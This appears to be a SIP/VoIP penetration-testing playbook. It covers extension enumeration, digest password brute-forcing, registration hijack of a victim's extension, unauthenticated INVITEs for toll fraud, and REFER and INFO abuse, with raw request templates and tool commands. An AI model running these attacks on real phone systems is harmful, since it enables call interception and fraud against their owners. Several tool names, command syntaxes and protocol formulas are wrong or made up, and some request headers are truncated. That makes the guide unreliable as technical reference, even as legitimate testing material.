# SIP (Session Initiation Protocol) — Field Playbook

## Scope & Preconditions

| Item | Requirement |
|---|---|
| Protocol | SIP/UDP 5060, SIP/TCP 5060, SIPS/TLS 5061 (RFC 3261). RTP media separate (default UDP 10000-20000). |
| Auth model | Most setups use Digest (RFC 2617) challenge/response; `REGISTER` usually authenticated, `INVITE` often not. |
| Tools | `nmap`, `sipsak`/`sipcheck`/`sipcrack` (SIPVicious / voiphopper), `tshark`, `openssl`, `sipp`, `python3`. |
| Access | Network path to the SIP proxy/registrar (UDP often filtered — prefer TCP 5060 or TLS 5061 for reliable recon). |
| Authorization | Run only against systems you own or are engaged to test. Registering/INVITing a number in use can disrupt live calls. |

SIP is text-based; everything below can be exercised with raw requests over `nc`/`socat`. Branch IDs (`z9hG4bK...`) and `Call-ID`/`From` tags must be unique per transaction or servers will treat the second request as a retransmission and ignore it.

## Target discovery

**When to use:** You have a hostname/IP list and need the SIP entry points and the roles of the hosts behind them.

1. Sweep UDP/TCP5060 and TLS 5061, plus common alternate ports (5061, 5080, 8888, 8443, 5062-5069).
2. Confirm the service responds as SIP (not just an open port).
3. Enumerate which methods each endpoint supports — a registrar, a proxy, and an outbound proxy behave differently.

```
nmap -sU -p 5060,5061,5080 --script sip-info,sip-enum,sip-methods -sV<target>
nmap -sT -p 5060,5061,5080,8888 --script sip-info,sip-enum,sip-methods -sV <target>
```

```
nmap -pU 5060 --script sip-brute <target>
```

Plain UDP scans frequently miss SIP; confirm with a real request:

```
printf 'OPTIONS sip:<domain> SIP/2.0\r\nVia: SIP/2.0/UDP 10.10.10.5;branch=z9hG4bK-a1\r\nMax-Forwards: 70\r\nTo: <sip:<domain>>\r\nFrom: <sip:probe@10.10.10.5>;tag=probe1\r\nCall-ID: probe-001@10.10.10.5\r\nCSeq: 1 OPTIONS\r\nContact: <sip:probe@10.10.10.5>\r\nContent-Length: 0\r\n\r\n' | nc -u -w 3 <target> 5060
```

## Method and role fingerprinting (OPTIONS)

**When to use:** Before anything intrusive — identifies the platform, software branch, and whether the host is a registrar/proxy/B2BUA.

1. Send OPTIONS to the AOR (address of record) domain and to the IP.
2. Read `Server`, `User-Agent`, `Allow`, `Supported`, `Require`, `Accept`, `Contact`, and `WWW-Authenticate` headers.
3. Note the response: `200 OK` = open, `401/407` = auth required (still informative), `403` = filtered, `405` = method not allowed, `404` = wrong AOR, `200` with `Allow` = full enumeration.
4. Cross-check the `Allow` list against expected: a device that answers `MESSAGE`/`INFO` but not `REFER` is likely a phone, not a proxy.

```
sipsak <domain>                    # OPTIONS probe, prints full headers
sipsak -c <sip:user@domain> <target-ip>   # OPTIONS with contact```

Raw OPTIONS:

```
OPTIONS sip:example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: sip:example.com
From: <sip:probe@pc33.example.com>;tag=1928301774
Call-ID: probe-002@pc33.example.com
CSeq: 1 OPTIONS
Contact: <sip:probe@pc33.example.com>
User-Agent: ExampleSIPClient/1.0
Content-Length: 0

```

Interpretation table:

| Response | Meaning | Next step |
|---|---|---|
| `200 OK` + `Allow:` | Endpoint enumerating | Run method-per-method checks |
| `401 Unauthorized` + `WWW-Authenticate: Digest realm=...` | Digest realm exposed | Crack / reuse creds |
| `407 Proxy Authentication Required` | Outbound proxy | REGISTER to proxy, `Proxy-Authorization` needed |
| `404 Not Found` | Wrong domain/AOR | Try other AORs from `Refer`/headers |
| `200 OK` with `Unsupported`/`Warning` headers | Software version hints | Correlate with CVE list for that branch |

## Extension and user enumeration

**When to use:** You need valid account names before attempting auth, INVITE, or voicemail access.

1. Probe standard endpoints for existence differences: `401` vs `403` vs `404` vs `200` per extension.
2. Use the SIPVicious enumerators; they vary the `Request-URI` user part and compare the response code.
3. Harvest names from other sources first: `Via`/`Contact` hosts, web pages on the same domain, DHCP/AD, historical DNS.

```
sip-enum -s<target-ip> -m GET -f 100-5000
sip-enum -s <target-ip> -m REGISTER -f 100-5000
```

```
nmap -sU -p 5060 --script sip-enum --script-args 'sip-enum.base=100-2000' <target>
```

Enumeration checks:

```
REGISTER sip:example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: <sip:100@example.com>
From: <sip:probe@pc33.example.com>;tag=1928301774
Call-ID: enum-100@pc33.example.com
CSeq: 1 REGISTER
Contact: <sip:probe@pc33.example.com>
Content-Length: 0

```

Response reading:

| Code | Interpretation |
|---|---|
| `200 OK` | Extension exists, no auth demanded (or auth bypass) |
| `401 Unauthorized` | Extension exists, digest required (most common) |
| `403 Forbidden` | Extension exists, registration blocked (policy) |
| `404 Not Found` | Extension does not exist |
| `407` | Proxy needs `Proxy-Authorization` |

## Digest authentication testing (REGISTER)

**When to use:** You have candidate usernames and want to determine whether weak/default credentials are in use, or whether registration can be replayed.

1. Capture the `WWW-Authenticate` challenge — note `realm`, `nonce`, `qop`, `algorithm`.
2. Verify the nonce is actually tracked: replay the same request with the same nonce/response. A server that accepts it is not validating nonces.
3. Test a small, approved password list against discovered extensions.
4. Check `nonce` lifetime / reuse window: a nonce valid for hours indicates weak nonce generation.

```
sipcrack <digest-file>
sipcrack -s <target-ip> -u100 -w /usr/share/wordlists/common.txt
```

```
nmap -pU 5060 --script sip-brute --script-args 'sip-brute.username=100,sip-brute.password=password' <target>
```

Preconditions for brute force: `max_brute_force` in `nmap/sip-brute.nse` (default 5000) must cover the list; UDP reliability is low — set `--max-rtt-timeout` high; throttle to avoid locking accounts.

Extract a digest response with `sipsak` / `tshark` and recompute it:

```
tshark -r sip.pcap -Y 'sip.Method == REGISTER' -T fields -e sip.WWWAuthenticate -e sip.Authorization
```

```
printf 'REGISTER sip:100@example.com SIP/2.0\r\nVia: SIP/2.0/UDP 10.10.10.5;branch=z9hG4bK-a2\r\nMax-Forwards: 70\r\nTo: <sip:100@example.com>\r\nFrom: <sip:100@example.com>;tag=probe1\r\nCall-ID: reg-001@10.10.10.5\r\nCSeq: 2 REGISTER\r\nContact: <sip:100@10.10.10.5>\r\nAuthorization: Digest username="100", realm="example.com", nonce="...", uri="sip:example.com", response="...", qop=auth, nc=00000001, cnonce="0a4f113b"\r\nContent-Length: 0\r\n\r\n' | nc -u -w 3 <target> 5060
```

## Registration hijack / contact overwrite

**When to use:** You have valid credentials (legitimate or cracked) and want to prove that registration for another extension's contact can be overwritten — i.e., call hijack.

1. Log in as a valid extension and confirm your contact is published.
2. Attempt to `REGISTER` the *victim* extension with your own `Contact` and `Expires: 3600`.
3. Confirm the change by re-querying the registrar (`Contact` of the victim) and by observing inbound calls route to your host.
4. Restore state: re-`REGISTER` the victim to its original contact with `Expires: 0` to unregister your override.

```
REGISTER sip:100@example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: <sip:100@example.com>
From: <sip:100@example.com>;tag=1928301774
Call-ID: hijack-001@pc33.example.com
CSeq: 3 REGISTER
Contact: <sip:100@10.10.10.99;transport=tcp>
Expires: 3600
Authorization: Digest username="100", realm="example.com", nonce="...", uri="sip:example.com", response="...", qop=auth, nc=00000002, cnonce="0a4f113b"
Content-Length: 0

```

Escalation checks after a successful overwrite:

```
sipp -s 100 -au 100 -ap<password> -m 1 -t 1 <target-ip> -sf /dev/null
```

## Unauthenticated call attempts (INVITE)

**When to use:** You want to prove that the system permits call setup without authentication — the classic toll-fraud / anonymous-PSTN condition.

1. Send INVITE to the internal extension with no `Authorization` header. Record the response code.
2. `100` → `180` → `200 OK` means the call was answered. `401` means auth is enforced for INVITE; `403` means policy block.
3. Send INVITE with a `Contact` pointing at your own IP to capture RTP media (audio path test).
4. Terminate with `ACK` then `BYE`, or `CANCEL` if still provisional.
5. Check whether an INVITE can reach an external/PSTN destination — that is the highest-impact toll-fraud finding. Only test with numbers you own or that are pre-approved.

```
INVITE sip:jdoe@example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: John Doe
From: Jane Smith ;tag=1928301774
Call-ID: a84b4c76e66710
CSeq: 314159 INVITE
Contact:
User-Agent: ExampleSIPClient/1.0
Allow: INVITE, ACK, CANCEL, OPTIONS, BYE, REFER, NOTIFY, MESSAGE, SUBSCRIBE, INFO
Content-Type: application/sdp
Content-Length: 147

v=0
o=jsmith 2890844526 2890842807 IN IP4 pc33.example.com
s=-
c=IN IP4 pc33.example.com
t=0 0
m=audio 49170 RTP/AVP 0
a=rtpmap:0 PCMU/8000
```

Transaction follow-ups:

```
ACK sip:jdoe@example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: John Doe ;tag=1928301774
From: Jane Smith ;tag=1928301774
Call-ID: a84b4c76e66710
CSeq: 314159 ACK
Content-Length: 0

```

```
BYE sip:jdoe@example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: John Doe ;tag=1928301774
From: Jane Smith ;tag=1928301774
Call-ID: a84b4c76e66710
CSeq: 314160 BYE
Content-Length: 0

```

Response code cheat sheet:

| Class | Codes | Operational meaning |
|---|---|---|
| 1xx | 100, 180, 183 | Provisional — still processing/ringing; CANCEL is valid |
| 2xx | 200, 202 | Accepted; INVITE answered → media path is live |
| 3xx | 300, 301, 302, 305 | Redirect — follow the `Contact`/`Location` to continue the attack surface map |
| 4xx | 400, 401, 403, 404, 408, 486 | Auth required, forbidden, absent user, busy |
| 5xx | 500, 501, 503 | Server-side fault or feature not implemented (fingerprinting signal) |
| 6xx | 600, 603, 604 | Globally unreachable/declined |

## Digest challenge weaknesses**When to use:** A 401 came back and you want to characterize why the challenge may be reusable or brute-forceable.

1. Nonce reuse — send the same `Authorization` twice; if the second succeeds, nonce validation is broken.
2. Stale nonce acceptance — replay after the `Expires`/`nonce` age you believe to be short.
3. `qop` absent (RFC 2069-style) — the response is `MD5(MD5(A1:nonce:HA1))` with no `nc`/`cnonce`, so a captured digest is replayable verbatim.
4. `algorithm=MD5-sess` or `SHA-256` — still brute-forceable offline if you capture the nonce+response+HA1 material; the challenge is the tool, not the hash.
5. Compare `realm` naming to the target's domains — realms often leak internal structure.

```
tshark -r sip.pcap -Y 'sip.CSeq.method == "INVITE" || sip.CSeq.method == "REGISTER"' \
  -T fields -e sip.auth_qop -e sip.auth_algorithm -e sip.auth_nonce -e sip.auth_response -e sip.auth_realm
```

## Information disclosure in headers and errors

**When to use:** You want low-noise, high-yield findings for a report — server banners, internal IPs, hostnames, and stack traces.

1. Compare responses to malformed requests to see what the server echoes back.
2. Look for `Server`, `X-*`, `Warning`, `Reason`, `Contact` with internal hosts, `Supported` extension lists.
3. Trigger errors with unsupported methods, oversized headers, and bad SDP to elicit `400`/`500` bodies containing stack traces or file paths.

```
MESSAGE sip:100@example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: <sip:100@example.com>
From: <sip:probe@pc33.example.com>;tag=1928301774
Call-ID: msg-001@pc33.example.com
CSeq: 4 MESSAGE
Content-Type: text/plain
Content-Length: 11

hello test

```

```
SUBSCRIBE sip:100@example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: <sip:100@example.com>
From: <sip:probe@pc33.example.com>;tag=1928301774
Call-ID: sub-001@pc33.example.com
CSeq: 5 SUBSCRIBE
Event: presence
Expires: 3600
Content-Length: 0

```

```
REFER sip:100@example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: <sip:100@example.com>
From: <sip:probe@pc33.example.com>;tag=1928301774
Call-ID: ref-001@pc33.example.com
CSeq: 6 REFER
Refer-To: <sip:200@example.com>
Referred-By: <sip:probe@pc33.example.com>
Content-Length: 0

```

| Probe | Success signal | Risk |
|---|---|---|
| `MESSAGE` | `200 OK` | Instant-message injection / spam / social-engineering vector |
| `SUBSCRIBE` + `Event: presence` | `200 OK` + `NOTIFY` | Presence leak, call-state disclosure, TLS cert harvesting from NOTIFY |
| `REFER` | `200 OK` / `202 Accepted` | Call transfer to attacker-controlled number (toll fraud) |
| `INFO` | `200 OK` | DTMF/key injection into active calls |
| `UPDATE` | `200 OK` | Mid-call SDP rewrite → media redirection |

## TLS / SIPS

**When to use:** The endpoint exposes 5061, or the org policy requires encrypted SIP — you need to test the TLS posture, not just the plaintext one.

1. Confirm TLS and enumerate the certificate.
2. Check whether the certificate's CN/SAN matches the host, and whether it is expired or self-signed.
3. Test for weak ciphers/TLS versions.
4. Check whether the client pins or verifies; many SIP stacks do not, so a rogue server can MITM plaintext-to-TLS downgrade attempts.

```
openssl s_client -connect <target>:5061 -servername <domain> -showcerts </dev/null
openssl s_client -connect <target>:5061 -tls1_2 </dev/null
openssl s_client -connect <target>:5061 -cipher 'DEFAULT:@SECLEVEL=0' </dev/null
```

```
nmap -p 5061 --script ssl-cert,ssl-enum-ciphers -sV <target>
```

```
tshark -r sip.pcap -Y 'tls.handshake.type == 11' -V | grep -i -E 'subject|issuer|not before|not after'
```

Findings to record: expired or mismatched certificate, missing SAN, `TLS_RSA_WITH_*` ciphers only, no client-cert requirement while the server exposes `sips:` URIs.

## RTP media and SDP exposure

**When to use:** A call was established (2xx) and you want to confirm where media flows, whether it is unencrypted, and whether RTP ports are open to the Internet.

1. Read the SDP `c=` and `m=` lines to get the media IP and port.
2. Check `a=rtpmap` for codec support (0=PCMU, 8=PCMA, 9=G722).
3. Confirm whether `a=crypto` (SRTP) is present — its absence means cleartext RTP.
4. Scan the advertised RTP port range; also check the signalling port is not the only thing exposed while RTP is wide open.
5. Capture a short call to confirm RTP flows unencrypted.

```
tshark -r sip.pcap -Y sdp -T fields -e sdp.connection_address -e sdp.media_port -e sdp.media
```

```
nmap -sU -p 10000-20000 --open <media-ip>
```

```
tshark -i eth0 -f 'udp portrange 10000-20000' -c 200 -w rtp.pcap
```

## Rate limiting and safe execution

**When to use:** Before running any brute force, enumeration sweep, or INVITE flood against a production system.

1. Cap attempts per extension (default: ≤5 password guesses; ≤1 INVITE attempt per target extension).
2. Never send INVITE to external or emergency numbers.
3. Avoid `CANCEL`-flooding or transaction-state attacks; they can drop live calls.
4. Prefer TCP5060 over UDP when the server supports it — fewer retransmissions, no phantom duplicate registrations.
5. Log everything: timestamps, request/response pairs, `Call-ID`/`branch`, and the exact source address used.

```
# controlled INVITE from a test harness, one call, immediate teardown
sipp -s 100 -m 1 -t 1 <target-ip> -sf invite.xml -mi <own-number> -sdp_file sdp.txt
```

## Evidence collection

**When to use:** You are about to hand off findings and need reproducible artifacts.

1. Save full pcap of every transaction (both directions) with `tshark`.
2. Export request/response pairs as text for each step; keep them verbatim.
3. Store the raw digest challenges (they are credential material — protect them).
4. Produce a per-finding mapping: technique → precondition (version/flag/access) → exact command → observed result.

```
tshark -i eth0 -f 'udp port 5060 or tcp port 5060' -w sip-session.pcap
tshark -r sip-session.pcap -Y 'sip' -T fields -e frame.time -e ip.src -e ip.dst -e sip.Method -e sip.Status-Code -e sip.To -e sip.From
```

## Tool reference

| Tool | Use |
|---|---|
| `nmap --script sip-info,sip-enum,sip-methods` | Service/version, extension and method discovery |
| `nmap --script sip-brute` | Credential testing (respect `max_brute_force`) |
| `sipsak` | OPTIONS/method probing, header dump |
| `sip-enum` / `sipcheck` / `sipcrack` | Extension enumeration, connectivity, digest cracking |
| `sipp` | Scripted call scenarios, load/transaction testing |
| `tshark` | Packet capture, header/SDP analysis |
| `openssl s_client` | SIPS certificate and cipher review |
| `nc`/`socat` | Hand-crafted SIP transactions for exact control |
